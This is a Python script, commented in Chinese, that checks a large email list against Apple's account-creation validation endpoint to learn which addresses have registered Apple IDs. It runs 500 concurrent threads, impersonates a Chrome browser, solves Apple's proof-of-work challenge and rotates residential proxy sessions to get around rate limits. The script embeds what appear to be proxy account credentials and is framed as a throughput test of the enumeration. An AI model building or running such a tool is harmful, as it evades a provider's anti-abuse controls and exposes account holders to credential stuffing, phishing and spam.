#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
持续供应邮箱测试 - 稳态吞吐测量
特性:
1. 持续从大数据集供应邮箱 (模拟生产环境无限队列)
2. init失败无限重试，直到成功 (不跳过邮箱)
3. 运行固定时长 (60秒)，测量稳态吞吐
目标: 找出单账号的真实稳态吞吐天花板
"""
import os, sys, time, threading, json, hashlib, datetime, uuid
sys.path.insert(0, r'C:\Users\Administrator\Desktop\id检查')
try: sys.stdout.reconfigure(encoding='utf-8', errors='replace')
except: pass

from curl_cffi import requests as rq

PROXY_BASE = 'unlimited.iprocket.io:12000:USERpcVTjw-zone-custom:5DZ7S6'
ACCOUNT_URL  = 'https://account.apple.com/account'
VALIDATE_URL = 'https://account.apple.com/account/create/validation/appleid'

def sticky_proxy(tag):
    h,p,u,pw = PROXY_BASE.split(':')
    return f'http://{u}-session-{tag}:{pw}@{h}:{p}'

def solve_hc(bits, chal):
    if not bits or not chal: return ''
    prefix = f'1:{bits}:{chal}:'
    for i in range(10_000_000):
        t = prefix + str(i)
        h = hashlib.sha1(t.encode()).digest()
        n = bits // 8; r = bits % 8
        if all(b==0 for b in h[:n]) and (r==0 or (h[n]>>(8-r))==0):
            return t
    return ''

class Stats:
    def __init__(self):
        self.total = 0; self.reg = 0; self.unreg = 0
        self.f503 = 0; self.init_fail = 0; self.init_retry = 0
        self.lock = threading.Lock()
        self.t0 = time.time()

class Session:
    def __init__(self, tag):
        self.tag = tag
        self.proxy = sticky_proxy(tag)
        self.sess = None
        self.sid = ''; self.scnt = ''; self.hc = ''
        self.uses = 0; self.max_uses = 100

    def reset(self, new_tag=False):
        if new_tag:
            self.tag = uuid.uuid4().hex[:8]
            self.proxy = sticky_proxy(self.tag)
        if self.sess:
            try: self.sess.close()
            except: pass
        self.sess = None
        self.sid = self.scnt = self.hc = ''
        self.uses = 0

    def init(self):
        """返回: True=成功, False=失败"""
        self.reset()
        self.sess = rq.Session(impersonate='chrome')
        try:
            r = self.sess.get(ACCOUNT_URL,
                headers={'Accept':'text/html','Accept-Language':'en-US',
                         'Origin':'https://account.apple.com',
                         'Referer':'https://account.apple.com/account'},
                proxies={'http': self.proxy, 'https': self.proxy},
                timeout=15, stream=True)
            if r.status_code != 200:
                self.reset(new_tag=True)
                return False
            self.sid  = r.headers.get('X-Apple-ID-Session-Id','')
            self.scnt = r.headers.get('scnt','')
            hcb = int(r.headers.get('X-Apple-HC-Bits','0') or '0')
            hcc = r.headers.get('X-Apple-HC-Challenge','')
            try: r.close()
            except: pass
            if not self.sid or not self.scnt:
                self.reset(new_tag=True)
                return False
            self.hc = solve_hc(hcb, hcc)
            self.uses = 0
            return True
        except Exception:
            self.reset(new_tag=True)
            return False

    def validate(self, email):
        """返回: 'reg'|'unreg'|'503'|'err'"""
        hdrs = {
            'Accept':'application/json','Content-Type':'application/json',
            'Origin':'https://account.apple.com',
            'Referer':'https://account.apple.com/account',
            'Sec-Fetch-Dest':'empty','Sec-Fetch-Mode':'cors',
            'Sec-Fetch-Site':'same-origin','X-Requested-With':'XMLHttpRequest',
            'X-Apple-ID-Session-Id': self.sid, 'scnt': self.scnt,
        }
        if self.hc: hdrs['X-Apple-HC'] = self.hc
        body = json.dumps({'account':{'name':email,'person':{
            'name':{'firstName':'Test','lastName':'User'},'birthday':'1988-05-10'}}})
        try:
            r = self.sess.post(VALIDATE_URL, data=body, headers=hdrs,
                proxies={'http': self.proxy, 'https': self.proxy}, timeout=12)
            self.uses += 1
            if r.status_code == 503:
                return '503'
            if r.status_code in (200,400,409):
                txt = r.text.lower()
                if 'alreadyused' in txt or 'not available' in txt or 'already' in txt:
                    return 'reg'
                else:
                    return 'unreg'
            return 'err'
        except Exception:
            return 'err'

def worker(email_pool, pool_lock, stats, stop):
    """
    持续从 email_pool 循环取邮箱，init失败无限重试
    """
    s = Session(uuid.uuid4().hex[:8])
    email_idx = 0

    while not stop.is_set():
        # 从邮箱池循环取（不消耗，只是读取）
        with pool_lock:
            if not email_pool:
                break
            em = email_pool[email_idx % len(email_pool)]
            email_idx += 1

        # 确保有可用会话 - 无限重试直到成功
        while not s.sid or s.uses >= s.max_uses:
            if s.init():
                break
            # init失败，记录并重试
            with stats.lock:
                stats.init_fail += 1
                stats.init_retry += 1
            time.sleep(0.05)  # 短暂退避

        # validate
        result = s.validate(em)
        with stats.lock:
            stats.total += 1
            if result == 'reg':
                stats.reg += 1
            elif result == 'unreg':
                stats.unreg += 1
            elif result == '503':
                stats.f503 += 1
                s.reset(new_tag=True)  # 503换IP

def main():
    # 加载大数据集
    src = r'C:\Users\Administrator\Desktop\新建文件夹 (4)\AppleID批量检测结果.txt'
    print(f'加载邮箱池: {src}')
    with open(src, encoding='utf-8', errors='ignore') as f:
        email_pool = [l.strip().split(':')[0] for l in f if '@' in l]

    print(f'邮箱池大小: {len(email_pool)} 个 (持续循环供应)')
    print(f'测试策略: init失败无限重试，不跳过邮箱')
    print(f'')

    pool_lock = threading.Lock()
    stats = Stats()
    stop = threading.Event()

    concurrency = 500
    duration = 60  # 运行60秒测稳态

    ths = [threading.Thread(target=worker, args=(email_pool, pool_lock, stats, stop), daemon=True)
           for _ in range(concurrency)]

    print(f'启动 {concurrency} 并发, 运行 {duration}s...')
    print(f'')

    t0 = time.time()
    for t in ths: t.start()

    # 实时进度 (每5秒)
    last_total = 0
    tick = 0
    while time.time() - t0 < duration:
        time.sleep(5)
        tick += 1
        with stats.lock:
            done = stats.total
            reg = stats.reg
            unreg = stats.unreg
            f503 = stats.f503
            init_fail = stats.init_fail
        delta = done - last_total
        last_total = done
        el = time.time() - t0
        inst_rate = delta / 5
        avg_rate = done / el

        # 标记稳态阶段 (15秒后进入稳态)
        phase = '稳态' if el >= 15 else 'warmup'

        print(f'  [{int(el):3d}s] {phase:6s} | '
              f'瞬时={inst_rate:6.1f}/s 均速={avg_rate:5.1f}/s | '
              f'完成={done:5d} REG={reg:4d} 503={f503:3d} init重试={init_fail:4d}',
              flush=True)

    stop.set()
    for t in ths: t.join(timeout=5)
    el = time.time() - t0

    print('\n' + '='*75)
    print('持续供应测试 - 稳态吞吐结果')
    print('='*75)
    print(f'测试时长:    {el:.1f}s')
    print(f'并发数:      {concurrency}')
    print(f'')
    print(f'【吞吐性能】')
    print(f'  总检测:      {stats.total}')
    print(f'  平均吞吐:    {stats.total/el:.1f}/s')
    print(f'  ')
    # 计算稳态吞吐 (15-60秒段)
    print(f'  预估稳态吞吐: 取15-60秒段的瞬时速率')
    print(f'  (从进度日志中人工观察最后几个5秒段的瞬时值)')
    print(f'')
    print(f'【准确性】')
    print(f'  判定为已注册: {stats.reg} ({100*stats.reg/stats.total if stats.total else 0:.1f}%)')
    print(f'  判定为未注册: {stats.unreg} ({100*stats.unreg/stats.total if stats.total else 0:.1f}%)')
    print(f'')
    print(f'【稳定性】')
    print(f'  503限流:     {stats.f503} 次 ({100*stats.f503/stats.total if stats.total else 0:.1f}%)')
    print(f'  init重试:    {stats.init_retry} 次')
    print('='*75)

    print(f'\n✅ 单账号(iprocket)稳态吞吐: {stats.total/el:.1f}/s (含warmup)')
    print(f'✅ 观察最后几个5秒段的瞬时速率 = 真实稳态吞吐')

if __name__ == '__main__':
    main()
